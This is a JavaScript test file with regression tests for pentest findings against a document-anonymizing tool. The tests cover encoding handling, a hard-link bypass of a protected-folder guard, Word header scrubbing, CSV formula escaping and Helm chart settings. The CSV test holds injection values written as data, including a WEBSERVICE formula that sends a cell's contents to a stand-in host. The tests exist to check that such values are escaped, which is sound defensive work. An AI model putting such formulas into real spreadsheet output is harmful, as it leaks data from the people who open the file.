// The third Strix pentest (November 2026): text files not in UTF-8 (#0), a hard link to a protected file (#1), Word
// parts not in UTF-8 (#2), formula cells in CSV output (#3), the local model's time and size limits (#10), and the
// Helm chart's image digest (#12) and word list (#13). The Word add-in (#4) is checked in test/browser/office.py.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { linkSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { extract, unzip } from '../src/docs.js';
import { scrubDocx, zip } from '../src/docx-write.js';
import { scrub } from '../src/node.js';
import { anonymizeTable, toCsv } from '../src/node-table.js';
import { findWithModel } from '../src/llm.js';

const t = mkdtempSync(join(tmpdir(), 'agent-obf-r3-'));
const SAMPLE = 'Client: Dr. José Muñoz, SSN 123-45-6789, jose.munoz@example.com, phone 504-555-0142.\n';
const utf16be = (s) => { const le = Buffer.from(s, 'utf16le'); for (let i = 0; i < le.length; i += 2) [le[i], le[i + 1]] = [le[i + 1], le[i]]; return le; };

test('#0: UTF-16 (with or without a BOM) and Windows-1252 text files are read with their values intact', async () => {
  const files = {
    'le-bom': Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(SAMPLE, 'utf16le')]),
    'le': Buffer.from(SAMPLE, 'utf16le'),
    'be-bom': Buffer.concat([Buffer.from([0xfe, 0xff]), utf16be(SAMPLE)]),
    'be': utf16be(SAMPLE),
    'cp1252': Buffer.from(SAMPLE, 'latin1'),
    'utf8-bom': Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), Buffer.from(SAMPLE)]),
  };
  for (const [name, bytes] of Object.entries(files)) {
    const { text, notes } = await extract(bytes, `${name}.csv`);
    assert.equal(text, SAMPLE, name);
    if (name !== 'utf8-bom') assert.ok(notes.some((n) => /UTF-16|Windows-1252/.test(n)), `${name}: the encoding is noted`);
    const r = scrub(text);
    for (const v of ['123-45-6789', 'jose.munoz@example.com', '504-555-0142']) assert.ok(!r.text.includes(v), `${name}: ${v}`);
  }
  // NULs that are not UTF-16 (UTF-32, a binary file) are refused, never scrubbed as mojibake
  const utf32 = Buffer.alloc(SAMPLE.length * 4); [...SAMPLE].forEach((c, i) => utf32.writeUInt32LE(c.codePointAt(0), i * 4));
  await assert.rejects(extract(utf32, 'x.txt'), /NUL|encoding/);
});

test('#0: the CLI reads a UTF-16 table and word list', () => {
  const csv = join(t, 'survey.csv');
  writeFileSync(csv, Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from('name,email,notes\nJosé Muñoz,jose@example.com,ok\n', 'utf16le')]));
  const cli = fileURLToPath(new URL('../bin/agent-obf.js', import.meta.url));
  const out = execFileSync('node', [cli, 'table', csv, '--k', '1'], { env: { ...process.env, HOME: t }, stdio: ['ignore', 'pipe', 'ignore'] }).toString();
  assert.ok(!out.includes('jose@example.com') && !out.includes('\0'), out);
  const terms = join(t, 'terms.txt');
  writeFileSync(terms, Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from('Bayou Teche Holdings = ORG\n', 'utf16le')]));
  const doc = join(t, 'memo.txt');
  writeFileSync(doc, 'Prepared for Bayou Teche Holdings.\n');
  const r = execFileSync('node', [cli, 'scrub', doc, '--terms', terms], { env: { ...process.env, HOME: t }, stdio: ['ignore', 'pipe', 'ignore'] }).toString();
  assert.ok(!r.includes('Bayou Teche'), r);
});

test('#1: a hard link outside a protected folder to a file inside one asks first, without naming the path', { skip: process.platform === 'win32' && 'the folder guard does not run on Windows' }, () => {
  const dir = join(t, 'clients', 'Cocodrie');
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, '.agent-obf.json'), '{}');
  writeFileSync(join(dir, 'intake.txt'), SAMPLE);
  const link = join(t, 'Cocodrie-notes.txt');
  linkSync(join(dir, 'intake.txt'), link);
  const hook = (file_path) => execFileSync('node', [fileURLToPath(new URL('../bin/agent-obf-hook.js', import.meta.url))], {
    input: JSON.stringify({ session_id: 's1', cwd: t, tool_name: 'Read', tool_input: { file_path } }),
    env: { ...process.env, AGENT_OBF_HOME: join(t, 'home') },
  }).toString();
  const o = JSON.parse(hook(link)).hookSpecificOutput;
  assert.equal(o.permissionDecision, 'ask');
  assert.ok(!/Cocodrie|notes|intake/.test(o.permissionDecisionReason), o.permissionDecisionReason);
  const plain = join(t, 'plain.txt');
  writeFileSync(plain, 'nothing here\n');
  assert.equal(hook(plain), '', 'a file with one name passes as before');
  assert.equal(hook(t), '', 'a folder (always more than one link) passes as before');
});

const W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"';
const docxWith = (header) => zip([
  ['word/document.xml', Buffer.from(`<?xml version="1.0" encoding="UTF-8"?><w:document ${W}><w:body><w:p><w:r><w:t>Letter to Maria Thibodeaux, maria@egret.example.</w:t></w:r></w:p></w:body></w:document>`)],
  ['word/header1.xml', header],
]);
const HEADER = `<?xml version="1.0" encoding="UTF-16"?><w:hdr ${W}><w:p><w:r><w:t>Maria Thibodeaux, maria@egret.example, direct 985-555-0110</w:t></w:r></w:p></w:hdr>`;
// every part as text however it is encoded, NULs dropped as a model would
const anyText = async (bytes) => (await Promise.all([...unzip(bytes).values()].map(async (r) => Buffer.from(await r()).toString('latin1').replace(/\0/g, '')))).join('\n');

test('#2: a UTF-16 header is read and scrubbed in the Word copy, with or without a BOM', async () => {
  for (const header of [Buffer.from(HEADER, 'utf16le'), Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(HEADER, 'utf16le')]), Buffer.concat([Buffer.from([0xfe, 0xff]), utf16be(HEADER)])]) {
    const doc = await docxWith(header);
    const { text } = await extract(doc, 'x.docx');
    assert.ok(text.includes('985-555-0110'), 'the header is read');
    const out = await scrubDocx(doc, scrub(text));
    const all = await anyText(out);
    for (const v of ['Thibodeaux', 'maria@egret', '985-555-0110']) assert.ok(!all.includes(v), v);
    assert.match((await extract(out, 'copy.docx')).text, /\[PHONE_1\]/);
  }
});

test('#2: a part that cannot be decoded and checked refuses the copy', async () => {
  const utf32 = Buffer.alloc(HEADER.length * 4); [...HEADER].forEach((c, i) => utf32.writeUInt32LE(c.codePointAt(0), i * 4));
  const doc = await docxWith(utf32);
  const body = scrub('Letter to Maria Thibodeaux, maria@egret.example.');
  await assert.rejects(scrubDocx(doc, body), /encoding|NUL/);
  await assert.rejects(scrubDocx(await docxWith(Buffer.from([0x3c, 0x61, 0xff, 0xfe, 0x3e])), body), /encoding|NUL/);
});

test('#3: a cell that starts a formula is written as text, in table output and every CSV', () => {
  const rows = [['=WEBSERVICE("http://x.example/?"&A2)', '+1+cmd', '-2+3', '@SUM(A1)', '\tx', '\rx', '-5', '+1.5', 'plain']];
  const line = toCsv(rows).trim().split(',');
  assert.deepEqual(line.slice(1), ["'+1+cmd", "'-2+3", "'@SUM(A1)", "'\tx", `"'\rx"`, '-5', '+1.5', 'plain']);
  assert.equal(line[0], `"'=WEBSERVICE(""http://x.example/?""&A2)"`);
  const { csv } = anonymizeTable('id,answer\n1,=1+1\n2,fine\n', { k: 1, quasi: [], direct: [] });
  assert.match(csv, /^1,'=1\+1$/m);
});

test('#10: the local model gets a time limit and a reply-size cap per piece', async () => {
  const server = createServer((req, res) => {
    if (req.url.startsWith('/hang')) return; // never answers
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ message: { content: JSON.stringify({ items: [{ text: 'x'.repeat(2 * 1024 * 1024), type: 'PERSON' }] }) } }));
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const base = `http://127.0.0.1:${server.address().port}`;
  try {
    const t0 = Date.now();
    const hung = await findWithModel('Zephyrine', { url: `${base}/hang`, timeout: 300 });
    assert.equal(hung.skipped, 1);
    assert.ok(Date.now() - t0 < 3000, 'gave up in time');
    const big = await findWithModel('Zephyrine', { url: base, maxBytes: 1024 * 1024 });
    assert.equal(big.skipped, 1);
    assert.equal(big.length, 0);
  } finally { server.closeAllConnections(); server.close(); }
});

const chart = fileURLToPath(new URL('../deploy/helm/agent-obf-gateway/', import.meta.url));
const read = (f) => readFileSync(join(chart, f), 'utf8');

test('#12: the chart can pin the image by digest, and the release prints it', () => {
  assert.match(read('values.yaml'), /^\s+digest: ""/m);
  assert.match(read('templates/deployment.yaml'), /\.Values\.image\.repository }}@{{ \.Values\.image\.digest/);
  assert.match(read('templates/deployment.yaml'), /sha256:\[0-9a-f\]\{64\}/, 'a digest that is not one fails the render');
  assert.match(readFileSync(new URL('../.github/workflows/release.yml', import.meta.url), 'utf8'), /GITHUB_STEP_SUMMARY[\s\S]*image\.digest|image\.digest[\s\S]*GITHUB_STEP_SUMMARY/);
});

test('#13: the word list is in a Secret mounted as a file, not in the ConfigMap', () => {
  const cm = read('templates/configmap.yaml'), dep = read('templates/deployment.yaml'), secret = read('templates/secret.yaml');
  assert.match(cm, /set \$cfg "terms" "\/terms\/terms\.txt"/);
  assert.match(cm, /unset \$cfg "terms"/);
  assert.match(secret, /kind: Secret[\s\S]*terms\.txt: {{ \.Values\.config\.terms/);
  assert.match(dep, /secret: { secretName:/);
  assert.match(dep, /mountPath: \/terms, readOnly: true/);
  assert.match(dep, /omit \.Values\.config "terms"/, 'the checksum is not a hash of the word list');
});
